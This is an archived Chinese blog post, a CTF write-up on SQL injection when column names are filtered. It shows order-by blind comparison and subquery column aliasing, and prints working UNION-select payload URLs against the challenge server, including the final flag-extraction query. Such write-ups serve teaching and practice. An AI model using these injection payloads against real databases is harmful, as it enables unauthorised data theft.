---
title: 一道题引发的无列名注入 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/no-column-name-injection
published_at: '2019-08-22'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
summary: 死活查不出来，应该是过滤了column关键字，没有列名怎么查出来数据呢？？？
license: 版权归原作者所有
content_hash: sha256:f63e4d86eaa354670f3b85d425f9841ff8ea4f0113ffcf516b68800448800a12
---

> **原文标题**：一道题引发的无列名注入 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/no-column-name-injection>
> **发布日期**：2019-08-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[CTF笔记](/categories/CTF%E7%AC%94%E8%AE%B0/)

# 一道题引发的无列名注入

死活查不出来，应该是过滤了column关键字，没有列名怎么查出来数据呢？？？

Y4er2019年8月22日3 分钟阅读

[#CTF](/tags/CTF/)

文章目录

[order by盲注](#order-by盲注)[子查询](#子查询)[写在文后](#写在文后)

@Syst1m的考核题

题目地址 <http://152.136.179.79:18084/> 传入id=3为flag的id。

常规联合查询注入

```
http://152.136.179.79:18084/?id=3 union select 1,2,3
```

三个字段

```
http://152.136.179.79:18084/?id=3 union select 1,2,(select table_name from information_schema.tables where table_schema=database())
```

拿到flag所在的表，继续查列名

```
http://152.136.179.79:18084/?id=3 union select 1,2,(select column_name from information_schema.columns where table_name='this_1s_th3_fiag_tab13')
```

死活查不出来，应该是过滤了column关键字，没有列名怎么查出来数据呢？？？

有两种方法

1. order by盲注
2. 子查询

本地测试建表

![20190822205338](./images/01.webp)

![20190822205621](./images/02.webp)

## order by盲注

order by用于根据指定的列对结果集进行排序。一般上是从0-9a-z这样排序，不区分大小写。

先来本地测试一下

![20190822210044](./images/03.webp)

可以看到我们构造的数据排在了第一行

![20190822210124](./images/04.webp)

仍然在第一行

![20190822210155](./images/05.webp)

当拿’q’和’pass’做比较时，我们构造的数据被排在了第二行。由此可以来根据不同的回显来逐位判断。

拿我们这道题来说

![20190822210915](./images/06.webp)

1的时候我们的数据在前

![20190822210948](./images/07.webp)

2的时候原始数据在前，说明第一位是1

然后判断第二位

![20190822211104](./images/08.webp)

1a的时候我们的数据在前

![20190822211144](./images/09.webp)

1b的时候原始数据在前，说明第二位是1a

由此逐位判断。

## 子查询

在无列名的情况下，用子查询可以很简单的将数据跑出来。

子查询是将一个查询语句嵌套在另一个查询语句中。在特定情况下，一个查询语句的条件需要另一个查询语句来获取，内层查询（inner query）语句的查询结果，可以为外层查询（outer query）语句提供查询条件。

![20190822214132](./images/10.webp)

**这个语句将列名转换为了1,2,3**，这个时候列名就已知了，我们可以用子查询将数据归并。

![20190822214824](./images/11.webp)

此时就能查出来数据了，然后我们再来看这个题。

我们已知了表名为`this_1s_th3_fiag_tab13`，但是不知道这个表有几个字段

![20190822220530](./images/12.webp)

可以用联合查询的方式来判断字段数。

查出数据

![20190822220706](./images/13.webp)

拿到我们这个题里来

![20190822220930](./images/14.webp)

payload

```
http://152.136.179.79:18084/?id=3 union select 1,2,x.2 from (select * from (select 1)a,(select 2)b,(select 3)c,(select 4)d union select * from this_1s_th3_fiag_tab13)x
```

子查询真是个好东西👍

## 写在文后

本文介绍了两种无列名注入的方式，很巧妙的在没有列名的情况下查出来数据，在实际利用中更推荐用子查询的方式，毕竟盲注有可能费力不讨好。

**文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。**

[← 上一篇**Encrypt Reverse Shell**](/posts/encrypt-reverse-shell/)

[下一篇 →**Laravel v5.8.x Pop Chain**](/posts/laravel58-pop-chain/)

Continue reading

## 相关文章

[CTF笔记](/categories/CTF%E7%AC%94%E8%AE%B0/)2019年9月12日2 分钟阅读

## [广东强网杯两道Web Writeup](/posts/guangdong-qwbctf-writeup/)

过滤字符数字下划线等等 长度小于等于27 然后调用GetYourFlag()函数即可，可以用按位取反。

[#CTF](/tags/CTF/)

[→](/posts/guangdong-qwbctf-writeup/)

[CTF笔记](/categories/CTF%E7%AC%94%E8%AE%B0/)2019年5月1日11 分钟阅读

## [ISCC 2019部分writeup](/posts/iscc-2019/)

注册用户名为admin'#，然后修改密码，用修改后的密码登录admin账号即可拿到flag。

[#CTF](/tags/CTF/)

[→](/posts/iscc-2019/)

[CTF笔记](/categories/CTF%E7%AC%94%E8%AE%B0/)2019年6月18日7 分钟阅读

## [Awd Note](/posts/awd-note/)

禁止修改文件夹内容chattr -R +i /var/www/html。

[#awd](/tags/awd/)[#note](/tags/note/)

[→](/posts/awd-note/)
